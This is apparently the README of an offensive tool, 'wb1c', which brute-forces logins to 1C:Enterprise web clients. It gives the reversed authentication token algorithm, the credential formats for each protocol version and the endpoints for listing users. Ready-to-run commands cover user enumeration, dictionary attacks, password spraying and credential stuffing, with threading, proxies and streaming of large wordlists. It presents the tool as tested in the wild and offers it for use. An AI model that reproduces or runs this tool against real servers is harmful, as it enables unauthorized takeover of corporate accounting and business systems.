# wb1c

Web credential bruter for 1C:Enterprise web clients.

I reversed the JavaScript from a 1C login page and figured out how the auth token is generated before being sent to the server.

## Files

| File | Description |
|------|-------------|
| `1c_bruter.py` | Python version (POC, tested in the wild) |
| `1c_bruter.go` | Go version — single binary, no dependencies, TLS 1.0+ for legacy corporate servers |

## Install

**Python:**
```bash
pip install -r requirements.txt
```

**Go** (produces a single static binary):
```bash
go build -o wb1c 1c_bruter.go
# Windows:
go build -o wb1c.exe 1c_bruter.go
```

## Flags

| Flag | Python | Go | Description |
|------|--------|----|-------------|
| `-u USER` | ✓ | ✓ | Single username |
| `-U FILE` | ✓ | ✓ | File with usernames (one per line) |
| `-p PASS` | ✓ | ✓ | Single password |
| `-P FILE` | ✓ | ✓ | File with passwords (one per line) |
| `-l` | ✓ | ✓ | Fetch users list from the server |
| `-v` | — | ✓ | Verbose: show every attempt including failures |
| `-t INT` | — | ✓ | Number of concurrent threads (default: 1) |
| `-o FILE` | ✓ | ✓ | Save results to file (written immediately as hits are found) |
| `-V VER` | `--version` | ✓ | Manual 1C version (e.g. `8.3.24.1691`) when auto-detection fails |
| `-locale LOC` | `--locale` | ✓ | Publication language (`ru_RU`, `en_US`, ...); auto-detected |
| `-proto P` | — | ✓ | Login protocol: `auto` (default), `legacy` (cred=base64 in query, ~8.2–8.3.13), `bs` (cred=base64(user\bpass) in query, 8.3.14–8.3.21), `token` (AES token in JSON, 8.3.22+) |
| `-probe` | — | ✓ | Diagnostics only: show version, locale, server responses, endpoints |
| `-proxy URL` | — | ✓ | Proxy: `http://host:port` or `socks5://host:port` |
| `-timeout N` | — | ✓ | HTTP request timeout in seconds (default: 30) |
| `-delay MS` | — | ✓ | Delay between attempts per worker, ms |
| `-retries N` | — | ✓ | Retries on network errors / HTTP 429, 5xx (default: 2) |
| `-ua STR` | — | ✓ | Custom User-Agent |

## File encoding (Go only)

The Go version auto-detects the encoding of `-U` and `-P` files and handles:

- **UTF-8** (default for Linux/macOS tools)
- **UTF-8 BOM** (some editors)
- **UTF-16 LE** — the default when you save a `.txt` file on Russian Windows (Notepad, Excel export)
- **UTF-16 BE**

No flags needed — BOM detection is automatic.

## Memory model (Go only)

For large-scale attacks, the Go version streams files instead of loading them fully into memory.
The mode is chosen automatically by comparing file sizes:

| Scenario | Auto-selected mode | Streamed | In memory |
|----------|--------------------|----------|-----------|
| Spray: big user list + 1–few passwords | **Spray** | `-U` file | passwords |
| Brute: small user list + big wordlist | **Brute** | `-P` file | users |
| Mixed: both files provided | Whichever file is **larger** gets streamed | larger file | smaller file |

The selected mode is printed before the run starts:
```
Режим: спрей (стриминг пользователей из файла)
Режим: брут (стриминг паролей из файла)
```

This means a 14M-entry wordlist (rockyou) or a 200k-entry AD user dump both work without filling RAM.

## Version auto-detection and 1C universality (Go)

Different 1C releases render the version differently:

| Response fragment | Where it comes from |
|-------------------|---------------------|
| `var VERSION = "8.3.24.1548"` | older 8.2/8.3 launcher page |
| `var version = "8.3.13.1644"` | 8.3.13+ launcher / authform page (lowercase!) |
| `mod_main.js?sysver=8.3.20.1710` | script URLs on the launcher page |
| `"version":"8.3.x.x"` / bare `8.x.x.x` | JSON/other pages |

The tool tries the publication root, `/authform.html`, `/mainform.html` and the
language sections (`ru_RU/`, `en_US/`, plus any locale found in the HTML), and
matches all of the patterns above. It also:

- **Normalizes the URL**: strips trailing `/`, `/index.html`, `/authform.html`, `mainform.html`, `/e1cib/...`, query and fragment. URLs with or without `https://` and with or without a locale suffix (`.../base/en_US`) work.
- **Detects the locale** from the page (`vl=`, `href/src`, quoted `"ru_RU"`) and picks the right endpoints: `/<base>/<locale>/e1cib/login` or `/<base>/e1cib/login`, and similarly for `e1cib/users`. 1C's URL scheme is `/<publication>/<lang>/<resource>`, so the bare path often does not exist on newer publications.
- **Calibrates the login endpoint** before the run: sends one request with a random credential, picks the working login URL among the candidates and remembers the server's "wrong credentials" signature. A login is reported only if the response differs from that baseline (or has no error markers), which catches servers that answer HTTP 200 with an error JSON for bad passwords.
- **Ends the session on a hit** (`POST .../e1cib/logout`) so the 1C license is not kept occupied.
- **Warns about** basic-auth/WAF/captcha pages, missing 1C markers on the page, no free licenses (HTTP 400), and a publicly downloadable `default.vrd` (including `Usr=`/`Pwd=` leakage).

### "Не удалось определить версию" — what it means

That message only means: the `/` page of the URL you passed did **not** contain the
old pattern `var VERSION = "..."`. Typical causes:

1. Newer 1C serves `var version = "..."` (lowercase) or only `?sysver=...` in script URLs — the old regex missed both.
2. You passed a URL with a trailing slash or with `/en_US` — the old code requested `.../en_US//` or a language directory instead of the publication root.
3. The publication path is wrong (404/custom page), the root is closed by Basic auth/WAF, or the login page is a custom/SSO (OIDC) page with no 1C markers at all.

Run `wb1c -probe <URL>` to see status codes, redirects, which page gave the
version and the candidate login/users URLs. If the version is genuinely not
exposed anywhere, set it manually: `wb1c -V 8.3.25.1367 ...` (and optionally
`-locale ru_RU`).

## Login protocols: `legacy` vs `bs` vs `token`

The `cred` format changed several times across 1C releases:

| Protocol | Versions | Request |
|----------|----------|---------|
| `legacy` | ~8.2–8.3.13 (e.g. 8.3.10.2299) | `POST <login>?version=X&cred=<base64("user:password")>&vl=<locale>&clnId=<uuid>` with an empty body |
| `bs` | 8.3.14–8.3.21 (verified on 8.3.17.1549) | `POST <login>?version=X&cred=<base64("user\x08password")>&vl=<locale>&clnId=<uuid>` with an empty body (0x08 = backspace separator) |
| `token` | 8.3.22+ (verified on 8.3.27.2130) | `POST <login>?version=X&vl=<locale>&clnId=<uuid>` with JSON body `{"cred": "<AES token>"}` |

Two pitfalls that make valid credentials look wrong:

- **Separator**: 8.3.14–8.3.21 join username and password with `\x08`, not `:`. Sending `user:pass` to a 8.3.17 server yields HTTP 402 *Неправильное имя пользователя или пароль* even for the right password.
- **`clnId`**: the web client always appends a random UUID `clnId=...` to the login URL. On 8.3.17 the server answers HTTP 400 `Bad request` if `clnId` is absent (even with the correct cred), so the tool always sends it.

With `-proto auto` the tool first fetches the target's own web-client JS (`scripts/mod_main_loader.js?sysver=<ver>`, pulled from the pages already probed) and detects the cred builder from its source: `"\b"` → `bs`, `":"` → `legacy`, `JSON.stringify({cred:...})` → `token`. If the JS cannot be fetched it falls back to the version ranges above. Before the run the tool calibrates the candidate login URLs with a random credential and keeps the protocol/URL the server answers as an auth endpoint (HTTP 402/401/403/200 instead of HTTP 400 "Bad request"); the chosen protocol is shown in the run header as `[legacy]`, `[bs]` or `[token]` and can be forced with `-proto`. With `-v` each failed attempt also shows the HTTP status and the server's `descr` text.

On a successful login 1C 8.3.14+ returns the session id in the `vrs-session` response header (not a cookie); the tool passes it to `POST .../e1cib/logout` to release the license.

## Usage Examples

### Recon — get users list

```bash
python 1c_bruter.py -l https://target/InfoBase
./wb1c -l https://target/InfoBase

# Diagnostics (Go): what does the server actually return?
./wb1c -probe https://target/InfoBase

# Manual version / locale when auto-detection cannot find them
./wb1c -V 8.3.24.1691 -locale ru_RU -u Administrator -p "Password123" https://target/InfoBase

# Save to file
python 1c_bruter.py -l -o users.txt https://192.168.1.100/accounting
./wb1c    -l -o users.txt https://192.168.1.100/accounting
```

### Check specific credentials

```bash
python 1c_bruter.py -u Administrator -p "Password123" https://target/InfoBase
./wb1c    -u Administrator -p "Password123" https://target/InfoBase

# Empty password
python 1c_bruter.py -u Administrator -p "" https://target/InfoBase
./wb1c    -u Administrator -p "" https://target/InfoBase
```

### Dictionary attack — one user, many passwords

```bash
python 1c_bruter.py -u Accountant -P passwords.txt https://target/InfoBase
./wb1c    -u Accountant -P passwords.txt https://target/InfoBase

# Go: verbose + save results
./wb1c -u Administrator -P passwords.txt -v -o results.txt https://target/InfoBase
```

### Password spraying — many users, one password

```bash
python 1c_bruter.py -U users.txt -p "Spring2024" https://target/InfoBase
./wb1c    -U users.txt -p "Spring2024" https://target/InfoBase

# Go: large AD dump — auto spray mode, 10 threads
./wb1c -U ad_users.txt -p "Spring2024!" -t 10 -o hits.txt https://target/InfoBase
```

### Credential stuffing — user list + password list

```bash
python 1c_bruter.py -U users.txt -P passwords.txt https://target/InfoBase
./wb1c    -U users.txt -P passwords.txt https://target/InfoBase

# Go: 10 threads; mode (spray vs brute) is chosen automatically
./wb1c -U users.txt -P passwords.txt -t 10 -o results.txt https://target/InfoBase
```

### Fetch users from server + bruteforce in one command

```bash
python 1c_bruter.py -l -P passwords.txt https://target/InfoBase
./wb1c    -l -P passwords.txt https://target/InfoBase
```

## Algorithm

```
key1     = AES256-CBC(data=rand(32), key=sha256(base64(sha1(password))))
key2     = AES256-CBC(data=rand(32), key=sha256(base64(sha1(upper(password)))))
payload  = [0x01, len(key1), key1, len(key2), key2, LE32(len(username)), username]
checksum = crc32(payload)
token    = base64(payload + LE32(checksum))
```
